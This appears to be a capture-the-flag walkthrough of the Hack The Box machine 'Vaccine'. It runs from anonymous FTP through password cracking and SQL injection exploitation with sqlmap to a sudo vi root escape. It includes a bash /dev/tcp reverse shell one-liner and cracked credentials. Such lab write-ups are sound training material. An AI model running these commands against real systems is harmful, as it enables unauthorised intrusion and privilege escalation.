# Hack The Box — Vaccine

**Platform:** Hack The Box  
**Machine:** Vaccine  
**Difficulty:** Very Easy  
**OS:** Linux  
**Status:** Retired  
**Category:** Infrastructure / Penetration Testing  

## Summary

Vaccine is a very easy Linux machine that emphasizes enumeration and password cracking. Anonymous FTP access exposes a password-protected backup archive which can be cracked to recover web application credentials. These credentials grant access to a PHP application vulnerable to SQL injection which leads to command execution as the `postgres` user. Finally, privilege escalation can be achieved by abusing misconfigured sudo permissions on `vi`.

![Machine info](/assets/vaccine/1.png)

## Enumeration

First, I started with a basic TCP port scan using Nmap.

```bash
nmap -sC -sV <target-ip>
```

The scan showed that several TCP ports were open:

```text
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

![Nmap scan](/assets/vaccine/2.png)

Since port `21` was open, I checked if anonymous login was allowed. 

```bash
nmap -sC <target-ip>
```

Anonymous login was successful, and the directory contained a single file: `backup.zip`.

![FTP anonymous access](/assets/vaccine/3.png)

## Web Enumeration

The website displayed a login page for "MegaCorp Login".

![HTTP login page](/assets/vaccine/4.png)

I tried some common credentials like `admin:admin`, but they did not work.

## Cracking the Backup Archive

I downloaded the `backup.zip` file from the FTP server and tried to unzip it. It was password-protected.

```bash
unzip backup.zip
```

I used `zip2john` to extract the hash from the archive and then cracked it with `john` using the `rockyou.txt` wordlist.

```bash
zip2john backup.zip > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

![John cracking zip](/assets/vaccine/4.png)

John successfully recovered the password: `741852963`.

After extracting the archive with the recovered password, I found two files: `index.php` and `style.css`.

```bash
unzip backup.zip
```

![Unzipping backup](/assets/vaccine/5.png)

## Source Code Analysis

I inspected the `index.php` file. It contained the login logic for the web application.

![index.php source](/assets/vaccine/6.png)

The source code revealed a hardcoded MD5 hash for the admin password:

```php
if($_POST['username'] === 'admin' && md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3") {
```

I used `hashcat` to crack this MD5 hash.

```bash
hashcat -a 0 -m 0 2cb42f8734ea607eefed3b70af13bbd3 /usr/share/wordlists/rockyou.txt
```

![Hashcat MD5 crack](/assets/vaccine/9.png)

The password was cracked: `qwerty789`.

## Initial Access

With the credentials `admin:qwerty789`, I logged into the web application. The dashboard displayed a car catalogue with a search functionality.


I noticed that the search parameter was passed via GET request:

```text
http://<target-ip>/dashboard.php?search=any&query=
```

![Cookie editor PHPSESSID](/assets/vaccine/10.png)

I tested for SQL injection by adding a single quote to the `search` parameter, which caused a database error. This confirmed the presence of a SQL injection vulnerability.

## SQL Injection and Command Execution

I used `sqlmap` to exploit the SQL injection. Since the session requires authentication, I extracted the `PHPSESSID` cookie from the browser using the Cookie-Editor extension.

![sqlmap os-shell connection](/assets/vaccine/12.png)

Then I ran `sqlmap` with the cookie to get an OS shell.

```bash
sqlmap -u 'http://<target-ip>/dashboard.php?search=any&query=' --cookie="PHPSESSID=<session-id>" --os-shell
```

![Reverse shell](/assets/vaccine/13.png)


`sqlmap` successfully established an OS shell as the `postgres` user.

## User Flag

I set up a netcat listener on my machine and used `sqlmap` to get a reverse shell for better stability.

```bash
nc -lvnp 443
```

```bash
bash -c "bash -i >& /dev/tcp/<my-ip>/443 0>&1"
```

![Reverse shell](/assets/vaccine/14.png)

After getting a shell, I searched for the user flag.


```bash
cat /var/lib/postgresql/user.txt
```

![User flag](/assets/vaccine/15.png)

User flag obtained.

## Privilege Escalation

I checked the sudo permissions for the `postgres` user.

```bash
sudo -l
```

The output showed that `postgres` could run `/bin/vi` as root.

I exploited this by running `vi` with sudo and then executing a shell command from within the editor.

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Once inside `vi`, I typed:

```text
:!/bin/bash
```

![Root flag](/assets/vaccine/17.png)

This spawned a root shell.

![Root shell](/assets/vaccine/18.png)

Root flag obtained.

## Why It Worked

The machine was vulnerable because anonymous FTP access exposed a password-protected backup archive. Cracking the archive revealed hardcoded credentials for the web application. The web application was vulnerable to SQL injection, which allowed command execution as the `postgres` user. Finally, the `postgres` user had sudo permissions to run `vi` as root, which allowed escaping to a root shell.

## Tools Used

- Nmap
- FTP
- zip2john
- John the Ripper
- Hashcat
- sqlmap
- Netcat
- Cookie-Editor
- sudo